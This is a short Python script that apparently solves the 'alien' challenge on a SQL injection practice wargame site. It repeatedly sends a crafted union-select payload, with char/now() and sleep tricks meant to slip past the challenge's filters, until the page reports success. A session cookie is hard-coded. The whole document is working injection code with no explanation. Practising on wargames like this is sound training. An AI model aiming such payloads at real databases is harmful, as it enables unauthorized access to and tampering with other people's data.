import requests

url = 'https://los.rubiya.kr/chall/alien_91104597bf79b4d893425b65c166d484.php'

payload = """0 union select concat(char(97+now()%2),0x646d696e) union select sleep(1)#' union select concat(char(97+(now()%2!=1)),0x646d696e) union select sleep(1)#"""

while True:
    print("Trying")
    res = requests.get(url, params={
        'no': payload
    }, cookies={'PHPSESSID': '63bga6m2e2u6lk6v5tijlodtg3'})
    
    if "sandbox2" in res.text:
        print("> Sandbox 1 escaped")
    if "clear" in res.text.lower():
        print("> Success")
        break